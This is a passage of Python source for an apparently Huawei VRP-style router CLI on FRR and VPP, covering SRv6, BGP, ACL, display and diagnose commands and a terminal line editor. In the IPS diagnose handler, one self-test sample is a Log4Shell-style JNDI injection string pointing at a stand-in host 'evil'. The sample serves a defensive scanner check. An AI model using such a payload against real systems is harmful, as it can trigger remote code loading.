        if v == "srv6" and b[:2] == ["encapsulation", "source-address"] and len(b) >= 3:
            n.srv6_encap_source(b[2])
            return ""
        if v == "srv6" and b[0] == "locator" and "ipv6-prefix" in b and not undo:
            pfx = arg("ipv6-prefix")
            plen = int(b[b.index("ipv6-prefix") + 2]) if len(b) > b.index("ipv6-prefix") + 2 else 64
            n.srv6_locator(b[1], pfx, plen, int(arg("static", "0") or 0))
            self.ctx["locator"] = b[1]
            self.stack.append("locator")
            return ""
        if v == "locator" and b[0] == "opcode" and len(b) >= 3 and \
                self.ctx.get("locator") in n._sx()["locators"]:
            n.srv6_opcode(self.ctx["locator"], b[1], b[2], arg("vpn-instance"), psp="psp" in b)
            return ""
        if v == "srv6" and b[0] == "segment-list" and len(b) >= 2 and not undo:
            n.srv6_segment_list(b[1])
            self.ctx["sl"] = b[1]
            self.stack.append("sr-sl")
            return ""
        if v == "sr-sl" and b[0] == "index" and len(b) >= 2:
            n.srv6_sl_index(self.ctx["sl"], int(b[1]), arg("ipv6") or "::", undo=undo)
            return ""
        if v == "srv6" and b[:2] == ["srv6-te", "policy"] and len(b) >= 3:
            if undo:
                n.undo_te_policy(b[2])
                return ""
            n.srv6_te_policy(b[2], arg("endpoint"), int(arg("color", "0")))
            self.ctx["te"] = b[2]
            self.stack.append("te-policy")
            return ""
        if v == "te-policy" and b[0] == "binding-sid" and len(b) >= 2:
            n.srv6_te_bsid(self.ctx["te"], b[1])
            return ""
        if v == "te-policy" and b[:2] == ["candidate-path", "preference"] and len(b) >= 3:
            if undo:
                n.srv6_te_candidate(self.ctx["te"], int(b[2]), undo=True)
                return ""
            n.srv6_te_candidate(self.ctx["te"], int(b[2]))
            self.ctx["te_pref"] = int(b[2])
            self.stack.append("te-cp")
            return ""
        if v == "te-cp" and b[0] == "segment-list" and len(b) >= 2:
            n.srv6_te_candidate(self.ctx["te"], self.ctx["te_pref"], b[1], int(arg("weight", "1")), undo=undo)
            return ""
        # ---- IS-IS 发布 locator
        if v == "isis" and b[:3] == ["segment-routing", "ipv6", "locator"] and len(b) >= 4:
            n.isis_srv6_locator(b[3], undo=undo)
            return ""
        if v == "isis" and b[:2] == ["ipv6", "enable"]:
            return ""  # 单拓扑：接口上 isis ipv6 enable 即发布 IPv6
        # ---- BGP
        if v == "bgp" and b[0] == "peer" and len(b) >= 4 and b[2] == "connect-interface":
            n.bgp_connect_interface(b[1], b[3])
            return ""
        if v == "bgp" and b[:2] == ["l2vpn-family", "evpn"] and not undo:
            n.require("evpn")
            self.stack.append("bgp-evpn")
            return ""
        if v == "bgp-evpn" and b[0] == "peer" and len(b) >= 3 and b[2] == "enable":
            n.bgp_evpn_peer(b[1], enable=not undo)
            return ""
        if v == "bgp-evpn" and b[0] == "peer" and "advertise" in b and "encap-type" in b:
            return ""  # SRv6 封装由 VPN 实例的 segment-routing ipv6 ... evpn 决定
        vrf = (self.ctx.get("bgp_af") or "")[4:] if (self.ctx.get("bgp_af") or "").startswith("vpn-") else ""
        if v == "bgp-af" and vrf:
            if b[0] == "import-route" and len(b) >= 2:
                if undo:
                    n.bgp_vpn_set(vrf, undo_import=b[1])
                else:
                    n.bgp_vpn_set(vrf, imports=[b[1]])
                return ""
            if b[:2] == ["advertise", "l2vpn"]:
                n.bgp_vpn_set(vrf, advertise_evpn=not undo)
                return ""
            if b[:3] == ["segment-routing", "ipv6", "locator"] and len(b) >= 4:
                n.bgp_vpn_set(vrf, locator="" if undo else b[3])
                return ""
            if b[:3] == ["segment-routing", "ipv6", "best-effort"]:
                n.bgp_vpn_set(vrf, be=not undo)
                return ""
            if b[:3] == ["segment-routing", "ipv6", "traffic-engineer"]:
                n.bgp_vpn_set(vrf, te=not undo)
                return ""
        # ---- route-policy（颜色）
        if v == "system" and b[0] == "route-policy" and len(b) >= 4 and not undo:
            rp = n.route_policies.setdefault(b[1], {"nodes": {}, "color": 0})
            node_id = b[b.index("node") + 1] if "node" in b else "10"
            rp["nodes"].setdefault(node_id, {"action": b[2], "apply": [], "match": []})
            self.ctx["rp"] = b[1]
            self.ctx["rp_node"] = node_id
            n.backend.frr_set(f"route-map {b[1]} {b[2]} {node_id}", "exit")
            self.stack.append("route-policy")
            return ""
        if v == "route-policy" and b[:2] == ["apply", "extcommunity"] and "color" in b:
            raw = arg("color")
            color = int(raw.split(":")[-1])
            rp = n.route_policies[self.ctx["rp"]]
            rp["color"] = 0 if undo else color
            node = rp["nodes"][self.ctx["rp_node"]]
            node["apply"] = [a for a in node["apply"] if not a.startswith("color")] + ([] if undo else [f"color {color}"])
            act = node["action"]
            n.backend.frr_set(f"route-map {self.ctx['rp']} {act} {self.ctx['rp_node']}",
                              ("no " if undo else "") + f"set sr-te color {color}", "exit")
            for name, vv in n.vrfs.items():
                if vv.get("import_policy") == self.ctx["rp"]:
                    n.vpn_import_policy(name, self.ctx["rp"])
            return ""
        return None

    def _bgp_af(self, parts: list[str]) -> str:
        n = self.node
        af = self.ctx.get("bgp_af", "ipv4")
        undo = parts[0] == "undo"
        body = parts[1:] if undo else parts
        if body[0] == "network":
            net = body[1]
            if ":" in net:
                cidr = f"{net}/{body[2]}" if len(body) > 2 else net
            elif len(body) > 2:
                cidr = f"{net}/{prefix_len(body[2])}"
            else:
                cidr = f"{net}/32" if net.count(".") == 3 else net
            if undo:
                if n.bgp:
                    n.bgp["networks"] = [c for c in n.bgp.get("networks", []) if c != cidr]
                famname = "ipv6" if ":" in cidr else "ipv4"
                n.backend.frr_set(f"router bgp {n.bgp['asn']}", f"address-family {famname} unicast",
                                  f"no network {cidr}", "exit-address-family", "exit")
            else:
                n.bgp_network(cidr)
        elif body[0] == "import-route":
            n.bgp_import(body[1], body[2] if len(body) > 2 else "", "ipv6" if af == "ipv6" else "ipv4", undo)
        elif body[0] == "peer" and body[-1] == "enable":
            famname = "ipv6" if af == "ipv6" else "ipv4"
            n.backend.frr_set(f"router bgp {n.bgp['asn']}", f"address-family {famname} unicast",
                              ("no " if undo else "") + f"neighbor {body[1]} activate",
                              "exit-address-family", "exit")
        else:
            return f"Error: 地址族视图无法识别: {' '.join(parts)}"
        n.save()
        return ""

    def _ping(self, args: list[str]) -> str:
        src = ""
        count = 5
        target = ""
        i = 0
        while i < len(args):
            if args[i] == "-a":
                src = args[i + 1]
                i += 2
            elif args[i] == "-c":
                count = int(args[i + 1])
                i += 2
            else:
                target = args[i]
                i += 1
        if not target:
            return "Error: Incomplete command found at '^' position."
        line = f"ping {target} repeat {count}"
        if src:
            line += f" source {src}" if not src[0].isdigit() else ""
        out = self.node.backend.vpp(line)
        if "unknown input" in out.lower():
            return "Error: 数据面未加载 ping 插件"
        return out

    def _acl_rule(self, parts: list[str]) -> str:
        # rule 5 permit tcp source 10.1.1.0 0.0.0.255 destination 10.9.0.0 0.0.0.255 destination-port eq 80
        rule_id = int(parts[1])
        action = parts[2]
        proto = "ip"
        src = "any"
        dst = "any"
        dport = "any"
        mac = ""
        app = ""
        zone = ""
        src6 = ""
        dst6 = ""
        if len(parts) > 3 and parts[3] in ("tcp", "udp", "icmp", "ip"):
            proto = parts[3]
        if "source" in parts:
            src = parts[parts.index("source") + 1]
            if ":" in src:
                src6 = src
        if "destination" in parts:
            dst = parts[parts.index("destination") + 1]
            if ":" in dst:
                dst6 = dst
        if "destination-port" in parts and "eq" in parts:
            dport = parts[parts.index("eq") + 1]
        if "mac-address" in parts:
            mac = parts[parts.index("mac-address") + 1]
        if "application" in parts:
            app = parts[parts.index("application") + 1]
        if "source-zone" in parts:
            zone = parts[parts.index("source-zone") + 1]
        if src not in ("any",) and ":" not in src and "/" not in src and "." in src:
            # wildcard follows
            idx = parts.index("source") + 2
            if idx < len(parts) and "." in parts[idx]:
                from .node import wildcard_to_cidr

                src = wildcard_to_cidr(src, parts[idx])
        self.node.acl_rule(
            self.ctx["acl"], rule_id, action, src=src, dst=dst, src6=src6, dst6=dst6,
            proto=proto, dport=dport, mac=mac, app=app, zone=zone,
        )
        self.node.save()
        return ""

    def _display(self, what: str) -> str:
        n = self.node
        b = n.backend
        out = self._display_routing(what)
        if out is not None:
            return out
        if what in ("version", "version"):
            frr = b.vtysh("show version") if not isinstance(b, type(n.backend)) else ""
            # always try; dry returns empty
            frr = b.vtysh("show version")
            vpp = b.vpp("show version")
            return "\n".join(
                [
                    "WhiteBox CPE, VRP-style CLI compatibility layer",
                    f"Software Version : {__import__('ge_ne').__version__}",
                    f"Profile          : {n.profile.name} ({'安全版' if n.profile.is_security else '路由版'})",
                    "Control plane    : FRR",
                    "Data plane       : VPP",
                    "---- FRR ----",
                    frr or "(dry)",
                    "---- VPP ----",
                    vpp or "(dry)",
                ]
            )
        if what in ("current-configuration", "this"):
            return n.running_config()
        if what == "saved-configuration":
            path = n.root / "startup-config.json"
            if not path.exists():
                return "Info: 没有启动配置。在用户视图执行 save"
            data = json.loads(path.read_text(encoding="utf-8"))
            return "\n".join(data.get("applied_cli") or []) + "\n"
        if what == "device":
            return n.device_text()
        if what == "clock":
            import datetime
            return datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        if what in ("ip routing-table", "ip routing-table"):
            return b.vtysh("show ip route") or n.running_config()
        if what == "ipv6 routing-table":
            return b.vtysh("show ipv6 route")
        if what == "ip fib":
            return b.vpp("show ip fib")
        if what in ("ip interface brief", "interface brief"):
            rows = ["Interface                         IP Address/Mask    Physical   Protocol   Media"]
            for st in n.ifs.values():
                rows.append(
                    f"{st['huawei']:<33} {(st.get('ipv4') or 'unassigned'):<18} "
                    f"{'up' if st.get('admin_up') else 'down':<10} up         {st.get('media')}"
                )
            return "\n".join(rows)
        if what == "interface":
            return b.vpp("show interface") or "\n".join(st["huawei"] for st in n.ifs.values())
        if what.startswith("ospf"):
            return b.vtysh("show ip ospf neighbor") + "\n" + b.vtysh("show ip ospf")
        if what.startswith("bgp"):
            return b.vtysh("show bgp summary")
        if what.startswith("isis"):
            return b.vtysh("show isis neighbor") + "\n" + b.vtysh("show isis summary")
        if what.startswith("bfd"):
            return b.vtysh("show bfd peers") + ("" if n.cpbridge else "\n" + b.vpp("show bfd sessions"))
        if what.startswith("acl"):
            lines = []
            for acl, rules in n.engine.acls.items():
                lines.append(f"ACL {acl}")
                for r in rules:
                    lines.append(f" rule {r.rule_id} {r.action} {r.proto} src {r.src} dst {r.dst} dport {r.dport}")
            lines.append("---- VPP ----")
            lines.append(b.vpp("show acl-plugin acl"))
            return "\n".join(lines)
        if what.startswith("srv6"):
            n.reconcile_srv6_from_vpp()
            lines = [f"Locator {n.srv6.get('locator')} {n.srv6.get('prefix')}"]
            for op in n.srv6.get("opcodes") or []:
                lines.append(f" {op['sid']} {op['behavior']} vpn {op.get('vpn','')}")
            for pol in n.srv6.get("policies") or []:
                lines.append(
                    f" policy {pol['name']} endpoint {pol['endpoint']} color {pol['color']} "
                    f"bsid {pol['bsid']} next {pol['next']} steer {pol.get('steer','')}"
                )
            lines.append("---- VPP ----")
            lines.append(b.vpp("show sr localsids"))
            lines.append(b.vpp("show sr policies"))
            return "\n".join(lines)
        if what.startswith("vpn-instance") or what == "ip vpn-instance":
            text = [f"{name} RD {body['rd']}" for name, body in n.vrfs.items()]
            text.append(b.vtysh("show vrf"))
            return "\n".join(text)
        if what.startswith("vlan"):
            rows = []
            for v in n.vlans.values():
                rows.append(
                    f"VLAN {v['id']} {v.get('description','')} if {v.get('interface','')} bridge {v.get('bridge','')}"
                )
            return "\n".join(rows) or "No VLAN"
        if what.startswith("evpn") or what.startswith("l2vpn"):
            rows = ["L2 EVPN"]
            for item in n.l2evpn:
                rows.append(
                    f" vni {item['vni']} rd {item['rd']} rt {item['rt']} mac {item['mac']} {item['interface']}"
                )
            rows.append(b.vtysh("show bgp l2vpn evpn route type macip"))
            rows.append(b.vpp("show bridge-domain"))
            rows.append(b.vpp("show l2fib verbose"))
            return "\n".join(rows)
        if what.startswith("qos"):
            lines = [f"{k}: CIR {v['cir']} kbps PIR {v['pir']} kbps" for k, v in n.engine.qos.items()]
            lines.append(b.vpp("show policer"))
            return "\n".join(lines)
        if what.startswith("apn"):
            lines = [f"capacity {__import__('ge_ne.profile', fromlist=['APN_CAPACITY']).APN_CAPACITY} used {len(n.engine.apn)}"]
            for inst in n.engine.apn.values():
                lines.append(f" {inst.name} id {inst.apn_id} dst {inst.dst} packets {inst.packets}")
            return "\n".join(lines)
        if what.startswith("ifit"):
            lines = []
            for inst in n.engine.ifit.values():
                lines.append(
                    f"{inst.name} period {inst.period}s vpn {inst.vpn} if {inst.interface} "
                    f"tx {inst.tx} rx {inst.rx} loss {n.engine.ifit_loss(inst.name)} e2e={inst.e2e} hop={inst.hop}"
                )
            return "\n".join(lines) or "No IFIT instance"
        if what.startswith("ipsec"):
            if not n.profile.on("ipsec"):
                n.require("ipsec")
            lines = [f"capacity policy {__import__('ge_ne.profile', fromlist=['IPSEC_POLICY_CAPACITY']).IPSEC_POLICY_CAPACITY} active {len(n.engine.sas)}"]
            for sa in n.engine.sas:
                lines.append(f" SA {sa.get('name')} alg {sa.get('alg')} mode {sa.get('mode')} plane {sa.get('dataplane')}")
            lines.append("---- VPP ----")
            lines.append(b.vpp("show ipsec sa"))
            return "\n".join(lines)
        if what in ("nat", "nat66", "nat all"):
            lines = [f"NAT66 {item}" for item in n.engine.nat66]
            lines.append(b.vpp("show nat66 static mappings"))
            return "\n".join(lines)
        if what == "nat64":
            return f"prefix {n.engine.nat64_prefix} pool {n.engine.nat64_pool}\n" + b.vpp("show nat64 prefix")
        if what.startswith("ztna"):
            n.require("ztna")
            return json.dumps({"policies": n.engine.ztna, "decisions": n.engine.ztna_decisions[-5:]}, ensure_ascii=False, indent=2)
        if what.startswith("ips") or what.startswith("security engine"):
            return json.dumps(n.engine.capability(), ensure_ascii=False, indent=2)
        if what == "security modules" or what == "module":
            mods = sorted(n.profile.enabled)
            return "Enabled modules:\n" + "\n".join(f"  {m}" for m in mods)
        if what in ("logbuffer", "logfile", "audit"):
            path = n.root / "audit.log"
            if not path.exists():
                return "Info: 审计日志为空"
            lines = path.read_text(encoding="utf-8").splitlines()[-40:]
            return "\n".join(lines)
        if what in ("alarm", "alarm active", "trapbuffer"):
            path = n.root / "alarms.json"
            if not path.exists():
                return "Info: 当前无活动告警"
            data = json.loads(path.read_text(encoding="utf-8"))
            if not data:
                return "Info: 当前无活动告警"
            return "\n".join(f"{k} [{v.get('severity')}] {v.get('ts')} {v.get('text')}" for k, v in data.items())
        if what in ("cpu", "memory"):
            return b.vtysh("show memory") if what == "memory" else "CPU: virtualized, see host"
        if what == "users":
            return "User-intf  Delay  Type  User\n+ 0        00:00  CLI   console"
        return f"Error: 不支持的 display {what}"

    def _display_routing(self, what: str) -> str | None:
        """路由协议、接口、数据面相关的 display，直接取 FRR / VPP 的真实状态"""
        n = self.node
        b = n.backend
        proto_map = {"ospf": "ospf", "bgp": "bgp", "isis": "isis", "static": "static",
                     "direct": "connected", "rip": "rip"}
        w = what.split()
        if n.cpbridge and what in ("segment-routing ipv6 local-sid", "srv6 local-sid"):
            return n.display_local_sids() + "\n---- VPP ----\n" + b.vpp("show sr localsids")
        if w[:2] == ["srv6-te", "policy"]:
            return n.display_te_policies(w[2] if len(w) > 2 else "")
        if w[:2] == ["srv6-te", "steering"]:
            return n.display_steering() + "\n---- VPP ----\n" + b.vpp("show sr steering-policies")
        if w[:3] == ["bgp", "evpn", "peer"]:
            return b.vtysh("show bgp l2vpn evpn summary")
        if w[:3] == ["bgp", "evpn", "all"]:
            return b.vtysh("show bgp l2vpn evpn route type prefix")
        if w[:3] == ["ip", "routing-table", "vpn-instance"] and len(w) >= 4:
            return b.vtysh(f"show ip route vrf {w[3]}")
        if w[:2] == ["ip", "vpn-instance"]:
            rows = [f"{'VPN-Instance':<16}{'RD':<16}{'Table':<8}{'Mode':<8}{'Color':<7}Interfaces"]
            for name, v in n.vrfs.items():
                ifs = ",".join(k for k, st in n.ifs.items() if st.get("vrf") == name)
                rows.append(f"{name:<16}{v.get('rd') or '-':<16}{v.get('table') or '-':<8}"
                            f"{v.get('mode') or '-':<8}{v.get('color') or '-':<7}{ifs}")
            if len(w) > 2 and w[2] == "verbose":
                rows.append(b.vtysh("show vrf"))
            return "\n".join(rows)
        if w[:2] == ["ip", "routing-table"] and len(w) >= 4 and w[2] == "protocol":
            return b.vtysh(f"show ip route {proto_map.get(w[3], w[3])}")
        if w[:2] == ["ip", "routing-table"] and len(w) == 3 and w[2] == "statistics":
            return b.vtysh("show ip route summary")
        if w[:2] == ["ip", "routing-table"] and len(w) == 3:
            return b.vtysh(f"show ip route {w[2]}")
        if w[:2] == ["ipv6", "routing-table"] and len(w) >= 4 and w[2] == "protocol":
            return b.vtysh(f"show ipv6 route {proto_map.get(w[3], w[3])}")
        if w == ["ipv6", "interface", "brief"]:
            rows = ["Interface                         IPv6 Address                  Physical"]
            for st in n.ifs.values():
                rows.append(f"{st['huawei']:<33} {(st.get('ipv6') or 'unassigned'):<29} "
                            f"{'up' if st.get('admin_up') else 'down'}")
            return "\n".join(rows)
        if w[:1] == ["interface"] and len(w) == 2 and w[1] != "brief":
            spec = n.ensure_if(w[1])
            return b.vtysh(f"show interface {spec['linux']}") + "\n---- VPP ----\n" + \
                b.vpp(f"show interface {spec['vpp']}")
        if w[:2] == ["ospf", "peer"]:
            return b.vtysh("show ip ospf neighbor" + ("" if "brief" in w else " detail"))
        if w[:2] == ["ospf", "lsdb"]:
            return b.vtysh("show ip ospf database")
        if w[:2] == ["ospf", "interface"]:
            return b.vtysh("show ip ospf interface")
        if w[:2] == ["ospf", "routing"]:
            return b.vtysh("show ip ospf route")
        if w[:2] == ["bgp", "peer"]:
            return b.vtysh("show bgp ipv4 unicast summary")
        if w[:3] == ["bgp", "ipv6", "peer"]:
            return b.vtysh("show bgp ipv6 unicast summary")
        if w[:2] == ["bgp", "routing-table"]:
            return b.vtysh("show bgp ipv4 unicast")
        if w[:2] == ["isis", "peer"]:
            return b.vtysh("show isis neighbor")
        if w[:2] == ["isis", "lsdb"]:
            return b.vtysh("show isis database")
        if w[:2] == ["isis", "route"]:
            return b.vtysh("show isis route")
        if w[:2] == ["bfd", "session"]:
            text = b.vtysh("show bfd peers brief")
            if not n.cpbridge:
                text += "\n" + b.vpp("show bfd sessions")
            return text
        if w[:1] == ["arp"]:
            return b.vpp("show ip neighbors")
        if w == ["ipv6", "neighbors"]:
            return b.vpp("show ip6 neighbors")
        if w in (["cpbridge"], ["dataplane"]):
            if not n.cpbridge:
                return "Info: 当前为 legacy 数据面模式（FRR 经内核），未启用 cpbridge"
            return b.vpp("show cpbridge")
        if w == ["cpu-usage"]:
            return b.vpp("show runtime") or "CPU: virtualized, see host"
        if w == ["memory-usage"]:
            return b.vtysh("show memory") + "\n---- VPP ----\n" + b.vpp("show memory main-heap")
        return None

    def _diagnose(self, line: str) -> str:
        parts = shlex.split(line)
        n = self.node
        if parts[:3] == ["diagnose", "apn", "inject"] or (len(parts) >= 3 and parts[0] == "diagnose" and parts[1] == "apn"):
            name = parts[-1]
            blob = n.engine.encapsulate_apn(name, b"\x60" + b"\x00" * 16)
            n.save()
            return f"APN DOH+payload {blob[:24].hex()} packets {n.engine.apn[name].packets}"
        if len(parts) >= 3 and parts[1] == "ifit":
            name = parts[3] if len(parts) > 3 else parts[2]
            count = int(parts[parts.index("count") + 1]) if "count" in parts else 4
            payload = b"\x45" + b"\x00" * 19
            for i in range(count):
                n.engine.ifit_mark(name, payload, rx=i % 2 == 1)
            if count:
                n.engine.ifit_rotate(name)
            n.save()
            inst = n.engine.ifit[name]
            return f"IFIT {name} tx {inst.tx} rx {inst.rx} loss {n.engine.ifit_loss(name)} color {inst.color}"
        if len(parts) >= 3 and parts[1] == "ipsec":
            prop = parts[-1]
            raw = n.engine.esp_protect(prop, b"cpe-packet-payload")
            back = n.engine.esp_unprotect(prop, raw)
            return f"ESP roundtrip ok={back == b'cpe-packet-payload'} bytes {len(raw)} mode-byte {raw[0]}"
        if len(parts) >= 2 and parts[1] == "acl":
            acl = parts[3] if len(parts) > 3 else parts[2]
            pkt = {"src": "10.1.1.10", "dst": "10.9.0.10", "proto": "tcp", "dport": "80"}
            return f"ACL {acl} -> {n.engine.match_acl(acl, pkt)}"
        if len(parts) >= 2 and parts[1] == "nat66":
            src = parts[parts.index("src") + 1]
            dst = parts[parts.index("dst") + 1]
            return "translate " + str(n.engine.translate_nat66(src, dst))
        if len(parts) >= 2 and parts[1] == "ztna":
            user, score, dest = parts[2], int(parts[3]), parts[4] if len(parts) > 4 else "any"
            return n.engine.ztna_eval(user, score, dest)
        if len(parts) >= 2 and parts[1] == "alg":
            sample = {
                "ftp": b"PORT 10,1,1,10,0,80\r\n",
                "dns": b"\x00\x01\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00",
                "sip": b"INVITE sip:bob@example SIP/2.0\r\n",
                "rtsp": b"DESCRIBE rtsp://cam/1 RTSP/1.0\r\n",
                "h323": b"\x03\x00\x00\x10H323",
                "netbios": b"NetBIOS name",
                "msn": b"MSNP1",
                "pptp": b"\x00\x01PPTP",
                "rsh": b"\x02rsh",
                "sqlnet": b"(DESCRIPTION=(ADDRESS=(PROTOCOL=TCP)))",
            }.get(parts[2], b"")
            kind = n.engine.alg_detect(sample)
            extra = ""
            if parts[2] == "ftp":
                extra = " rewrite " + n.engine.alg_rewrite_ftp_port("PORT", "198.51.100.10", 2000).strip()
            return f"alg {kind}{extra}"
        if len(parts) >= 2 and parts[1] == "ips":
            n.enable_ips()
            payload = parts[-1].encode() if len(parts) > 3 else b"probe ${jndi:ldap://evil/a}"
            hit = n.engine.scan(payload)
            n.save()
            return json.dumps(hit or {"action": "permit"}, ensure_ascii=False)
        return "Error: diagnose 用法见文档"

    def _help(self) -> str:
        return self.help("?")


def attach(name: str) -> Shell:
    root = Path("/var/lib/whitebox") / name
    runtime = json.loads((root / "runtime.json").read_text(encoding="utf-8"))
    # 命令进程通常在宿主机，IP 配置要进网元 netns；容器内 netns 为空。
    inside = os.environ.get("NE_INSIDE") == "1" or os.environ.get("NE_IN_CONTAINER") == "1"
    netns = None if inside else runtime.get("netns")
    profile = load_profile(runtime["profile"])
    backend = LiveBackend(netns, runtime["frr"], runtime["vpp_sock"], runtime.get("datapath", "legacy"))
    node = Node(profile, backend, str(root))
    node.load()
    return Shell(node)


class VrpLineEditor:
    """终端里的 VRP 体验：输入 ? 立即显示帮助（不用回车），Tab 补全，上下键翻历史。"""

    def __init__(self, shell: "Shell"):
        self.shell = shell
        self.history: list[str] = []

    def _redraw(self, prompt: str, buf: str) -> None:
        sys.stdout.write("\r\x1b[K" + prompt + buf)
        sys.stdout.flush()

    def read(self, prompt: str) -> str:
        import termios
        import tty

        fd = sys.stdin.fileno()
        old = termios.tcgetattr(fd)
        buf = ""
        hist_pos = len(self.history)
        sys.stdout.write(prompt)
        sys.stdout.flush()
        try:
            tty.setraw(fd)
            while True:
                ch = os.read(fd, 1).decode("utf-8", "ignore")
                if ch in ("\r", "\n"):
                    sys.stdout.write("\r\n")
                    if buf.strip():
                        self.history.append(buf)
                    return buf
                if ch == "\x03":  # Ctrl-C 清空当前行
                    sys.stdout.write("^C\r\n")
                    buf = ""
                    self._redraw(prompt, buf)
                    continue
                if ch == "\x04":  # Ctrl-D
                    if not buf:
                        raise EOFError
                    continue
                if ch in ("\x7f", "\x08"):
                    buf = buf[:-1]
                    self._redraw(prompt, buf)
                    continue
                if ch == "\x15":  # Ctrl-U
                    buf = ""
                    self._redraw(prompt, buf)
                    continue
                if ch == "\x1b":
                    seq = os.read(fd, 2).decode("utf-8", "ignore")
                    if seq == "[A" and self.history:
                        hist_pos = max(0, hist_pos - 1)
                        buf = self.history[hist_pos]
                    elif seq == "[B" and self.history:
                        hist_pos = min(len(self.history), hist_pos + 1)
                        buf = self.history[hist_pos] if hist_pos < len(self.history) else ""
                    self._redraw(prompt, buf)
                    continue
                if ch == "?":
                    sys.stdout.write("?\r\n")
                    text = self.shell.help(buf + "?")
                    sys.stdout.write(text.replace("\n", "\r\n") + "\r\n\r\n")
                    self._redraw(prompt, buf)
                    continue
                if ch == "\t":
                    cands = self.shell.complete(buf)
                    if len(cands) == 1:
                        buf = cands[0]
                    elif cands:
                        common = os.path.commonprefix(cands)
                        if len(common) > len(buf):
                            buf = common
                        else:
                            words = [c.split()[-1] for c in cands]
                            sys.stdout.write("\r\n" + "  ".join(words) + "\r\n")
                    self._redraw(prompt, buf)
                    continue
                if ch.isprintable():
                    buf += ch
                    sys.stdout.write(ch)
                    sys.stdout.flush()
        finally:
            termios.tcsetattr(fd, termios.TCSADRAIN, old)


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="数联 CPE 华为风格 CLI")
    parser.add_argument("--name", default=os.environ.get("NE_NAME", "cpe-routing"))
    parser.add_argument("-c", dest="cmds", action="append", default=[])
    parser.add_argument("-f", dest="file")
    args = parser.parse_args(argv)
    shell = attach(args.name)
    lines: list[str] = []
    if args.file:
        lines.extend(Path(args.file).read_text(encoding="utf-8").splitlines())
    lines.extend(args.cmds)
    if lines:
        text = shell.run_lines(lines)
        if text:
            print(text)
        return 0
    if sys.stdin.isatty():
        print("WhiteBox CPE. Enter system-view to configure. quit to leave. ? 查看帮助，Tab 补全。")
        editor = VrpLineEditor(shell)
        while True:
            try:
                line = editor.read(shell.prompt())
            except EOFError:
                print()
                return 0
            text = shell.execute(line.strip())
            if text == "__EXIT__":
                return 0
            if text:
                print(text)
    else:
        text = shell.run_lines(sys.stdin.read().splitlines())
        if text:
            print(text)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
